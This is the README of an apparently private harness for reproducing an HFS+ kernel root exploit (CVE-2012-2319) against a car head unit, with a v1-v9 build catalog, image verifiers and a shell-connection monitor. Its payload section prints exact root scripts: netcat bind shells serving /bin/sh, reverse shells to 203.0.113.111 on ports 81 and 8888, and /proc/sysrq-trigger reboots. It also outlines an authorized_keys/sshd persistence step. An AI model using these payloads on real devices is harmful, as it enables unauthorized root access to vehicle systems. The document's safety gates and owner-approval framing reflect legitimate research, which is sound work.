# Tony HFS+ workqueue reproduction harness

Status: 2026-12-29 03:30 CET. Private repository only. This contains
controlled exploit metadata, not a ready-to-run exploit package.

## What this is - and what it is not

Tony's 08 side listed the v1-v9 workqueue builders, images, validators,
08 `vmlinux.elf`, `hfsplus.ko`, reports and logs in a complete 213-file
manifest, but **none of those files have been transferred to this Mac**.
The project lead reported on 2026-12-29 that Tony's approval for everything
has been obtained; approval does not move bytes, and no bundle or download
path is present. Only the two answer Markdown files arrived.

This directory is therefore the executable part that can be built and
tested from the transferred information:

- an ordered v1-v9 catalog with every exact payload that was printed in the
  answers and an explicit gap marker where the answer text omitted one;
- a verifier for the 213-file manifest;
- a per-version preflight that says exactly which original artifacts are
  still missing;
- a raw/USB image structural verifier (MBR type `0xaf`, LBA 2048, HFS+
  header, raw image embedded at USB offset `0x100000`, SHA-256);
- a network monitor for reverse-connect and forward-listener probes, with a
  hard success criterion of `uid=0(root)`.

The original `build_hfsplus_*.py`, `build_fallback.py`,
`build_workqueue_*.py`, validators, base images and 08 kernel files are
**not included and were not reconstructed**. Hashes are not source code.
No working shell image exists in the record.

## Owner approval and transfer status

- Project lead statement (2026-12-29 03:05 CET): Tony's approval for
  everything has been obtained; all information should be pushed to the
  private GitHub repo.
- Actual receipt on this Mac: **no Tony bundle bytes**, no corrected 72-ID
  answers file (`8ca8d376...`), no `.zip`, `vmlinux.elf`, base image or
  builder scripts. Searches over Downloads, home and the workspace found
  no file matching the known artifact sizes.
- Required action: place the approved bundle in a local directory (or give
  the transfer path). Then run `verify-bundle` and `preflight`; both must be
  clean before using any original builder or image.

## Missing-file intake layout

The default verifier expects an extraction with the three roots used by
Tony's manifest:

```text
<bundle>/
  P/...                         # P/experiments/... and P/logs/...
  F/analysis/...                # installed 08 module, PSdZData 4.02.13 extracts
  CAF/CAFD_00000DED_003_015_028.ncd
```

If the tree is split elsewhere, pass `--p-root`, `--f-root` and
`--cafd-dir` explicitly. Raw and sanitized copies differ in SHA-256;
`verify-bundle` treats any changed byte as non-matching. It never marks a
sanitized copy as an original.

## Quick start

Run from the repository root:

```sh
python3 -m repro.tony_hfsplus.cli versions
python3 -m repro.tony_hfsplus.cli manifest
python3 -m repro.tony_hfsplus.cli testcard --version v8
python3 -m repro.tony_hfsplus.cli verify-bundle --bundle-root /path/to/bundle
python3 -m repro.tony_hfsplus.cli preflight --bundle-root /path/to/bundle --all
python3 -m repro.tony_hfsplus.cli verify-images --version v8 \
  --raw <raw.img> --usb <usb.img>
python3 -m repro.tony_hfsplus.cli monitor --version v8 --target <HU_IP> --timeout 600
```

Tests of the harness itself:

```sh
python3 -m unittest discover -s repro/tony_hfsplus/tests -t . -v
```

The repository-local monitor logs go to `repro/tony_hfsplus/runs/`, which is
git-ignored. Original manifests, image hashes and paths come from
[`references/other-owner-answers-2026-12-29/ANSWERS-REMAINING-TONY-2026-12-29.md`](../../references/other-owner-answers-2026-12-29/ANSWERS-REMAINING-TONY-2026-12-29.md).

## v1-v9 catalog

| Version | Builder in manifest | Field outcome | Root helper | Shell |
| --- | --- | --- | --- | --- |
| v1 | `build_workqueue_probe.py` | unattributed restart; background marker; no listener | not genuine | no |
| v2 | `build_workqueue_robust_probe.py` | "leyendo"; no listener | not proven | no |
| v3 | `build_workqueue_sentinel_probe.py` | SysRq marker 17:24:30.803 | **proven** | no |
| v4 | `build_workqueue_foreground_probe.py` | no connection; manual restart | not proven | no |
| v5 | `build_workqueue_timeout_probe.py` | SysRq marker 18:04:17 | **proven** | no |
| v6 | `build_workqueue_reverse_probe.py` | no reverse connection; inferred marker | inferred only | no |
| v7 | `build_workqueue_reverse_dual_probe.py` | no connection; unrelated HBMost white screen | not proven | no |
| v8 | `build_workqueue_v8_probe.py` | "leyendo" ~10 min; no 81/3806 | not proven | no |
| v9 | `build_workqueue_v9_probe.py` | offline PASS; USB written; no validated field run | not tested | no |

Full builder/raw/USB/validator SHA-256 values are printed by
`testcard --version <vN>` and are all present in manifest Appendix A
(sections A.6, A.7 and A.9), not copied into this README.

### Exact documented payload scripts

The helper runs `/bin/sh -c <script>` as root. The exact scripts printed in
the answers are:

```sh
# v3
/bin/busybox nc -ll -p65200 -e/bin/sh&/bin/busybox nc -ll -p3490 -e/bin/sh&(/bin/sleep 90;[ -e /tmp/.wq2 ]||echo b>/proc/sysrq-trigger);/bin/sleep 86400

# v4
/bin/busybox nc -ll -p65200 -e/bin/sh||/bin/busybox nc -ll -p3490 -e/bin/sh

# v5
/usr/bin/timeout -t 60 /usr/bin/nc -ll -p65200 -e/bin/sh;[ -e /tmp/.wqo ]&&exec /usr/bin/nc -ll -p65200 -e/bin/sh||echo b>/proc/sysrq-trigger

# v7
PATH=/usr/bin;I=203.0.113.111;for p in 81 8888;do timeout -t 20 nc $I $p -e/bin/sh;[ -e /tmp/.wqo ]&&exec nc $I $p -e/bin/sh;done;echo b>/proc/sysrq-trigger

# v8; $I = 203.0.113.111 in the 08 run
/usr/bin/timeout -t 40 nc $I 81 -e/bin/sh;[ -e /tmp/.wqo ]&&exec nc $I 81 -e/bin/sh;timeout -t 300 nc -ll -p3806 -e/bin/sh
```

The transferred answer texts do **not** print full commands for v1, v2, v6
or v9:

- v1: foreground 3806 listener plus background
  `(sleep 20;echo b>/proc/sysrq-trigger)&`; the exact full script is only in
  the builder.
- v2: background listeners on 3806/3807 plus iptables, no marker; exact
  script not printed.
- v6: printed fragments start `/usr/bin/timeout -t 90 /usr/bin/nc
  203.0.113.111 81 -e/bin/sh;[ -e /tmp/.wqo ]&&exec ` and end
  `||echo b>/proc/sysrq-trigger`; the exec target was elided with `...`.
- v9: described as `/bin/busybox nc -w 15` to 81 then 8888, sentinel then
  persistent reverse, then SysRq marker; exact script not printed.

`testcard --version <vN>` shows these gaps explicitly. Do not treat a
reconstructed guess as Tony's original builder.

### Why there is no shell

- v3 and v5 prove root-helper execution only through a foreground SysRq
  marker (`/bin/sleep 90`, root-only `/proc/sysrq-trigger`) that caused
  observable restarts.
- No version produced an interactive shell, SSH session, listener, `uid=0`
  capture or shell transcript.
- v4 failed because 65200/3490 were not reachable; v8's cause remains
  unresolved; v9 is unconfirmed in the field. Background jobs failed when
  `/dev/null` was absent in the helper context.
- R2-pure (write `04 86`, install `authorized_keys`, start sshd) was never
  attempted because root was never obtained.

Replicating the root-helper proof requires the original 08 artifacts
(`vmlinux.elf`, reference `hfsplus.ko`, base raw/USB pair, builders and
Unicorn/chroot validators) plus the 08 target/bench. It cannot be done from
hashes or the answer text alone. A shell requires a new delivery design or
R2-pure after a proven root helper, and a restorable bench before the 26
daily driver.

## Ordered reproduction procedure (once the bundle arrives)

1. **Intake:** run `verify-bundle`; require all 213 entries OK. If Tony
   supplied sanitized copies, obtain a new manifest and treat only those new
   hashes as authoritative.
2. **Read the originals:** `INFORME_MAESTRO...` (91,336 bytes) and
   `INFORME_ROP_HFS_CVE2012_2319_ROOT_SSHD_2026-12-24.md` (22,269 bytes)
   contain the full stage-1/pivot and struct layout that the transferred
   answers only summarize.
3. **Offline validation first:** use the version-specific validators listed
   by `testcard` (Unicorn fullpath/helper-unit, then chroot without
   `/dev/null`). This needs Linux/WSL2 Python, Unicorn 2.1.4, pyelftools,
   qemu-arm-static 8.2.2 and the 008 BusyBox. Builders were run on Windows
   Python 3.12.6 with stdlib only and contain hard-coded paths.
4. **Rebuild/verify images:** original builders take no CLI arguments and
   hash-check base raw `6c4d...efb9` / base USB `6178...18b7`. Rebuilt
   originals must match the manifest hashes; sanitized/repointed builders
   will not. `verify-images` also checks MBR/HFS+/embedding structure.
5. **Bench gate:** no write test on the 26 car. Use a restorable bench,
   with backup/rollback rehearsed and the owner present. Never boot with the
   stick inserted; remove it on white screen, reboot or timeout. A `SysRq`
   marker is a reboot test, not a shell test.
6. **Field monitor:** use `monitor` for the selected version. Default ports:
   - v1: forward 3806
   - v2: forward 3806/3807
   - v3: forward 65200/3490 (plus marker reboot)
   - v4: forward 65200/3490
   - v5: forward 65200 (plus marker reboot)
   - v6: reverse 81 (plus marker)
   - v7: reverse 81/8888 (plus marker)
   - v8: reverse 81 and forward 3806 (non-rebooting)
   - v9: reverse 81/8888 (plus marker)
7. **Success criterion:** the monitor exits 0 only for a connected shell with
   `uid=0(root)`. A connection without `uid=0`, a "leyendo" screen or a reboot
   is logged as failure/incomplete.
8. **Record:** save the monitor log, build metadata, hashes and timeline;
   update the knowledge DB. Do not reuse any 08 image or address on 26.

## Manifest anomaly: v11 validators exist

Appendix A lists these v11 files:

- `tools/unicorn_workqueue_v11_fullpath.py`
- `tools/unicorn_workqueue_v11_helper_unit.py`
- `evidence/unicorn_workqueue_v11_fullpath.txt`
- `evidence/unicorn_workqueue_v11_helper_unit.txt`

Appendix A contains **no v10/v11 builder, image, raw/USB pair, build metadata
or field result**, and the answer text never mentions v11. `manifest` and
`preflight` print this discrepancy. Treat it as a live question for Tony:
there may be at least one later offline build after v9. Request its source,
images and results before treating v9 as the latest version.

## Files

| File | Purpose |
| --- | --- |
| `manifest.py` | Parse/validate the 213-entry Appendix A manifest |
| `versions.py` | Ordered v1-v9 metadata and documented payloads |
| `bundle.py` | Resolve manifest paths and verify a local bundle |
| `images.py` | Raw/USB structural checks and SHA-256 |
| `net_harness.py` | Reverse-listener and forward-poll shell monitor |
| `cli.py` | Commands described above |
| `tests/test_tony_hfsplus.py` | 15 stdlib tests |

## Related evidence

- [Tony follow-up answers analysis](../../reports/TONY-FOLLOWUP-ANSWERS-ANALYSIS-2026-12-29.md)
- [08 answers analysis](../../reports/OTHER-OWNER-ANSWERS-ANALYSIS-2026-12-29.md)
- [Archived raw answers](../../references/other-owner-answers-2026-12-29/README.md)
- [Server handoff and PSdZData tasks](../../docs/00_SERVER-UEBERGABE-2026-12-29.md)
- [Attack plan](../../reports/ATTACK-PLAN-2026-12-29.md)
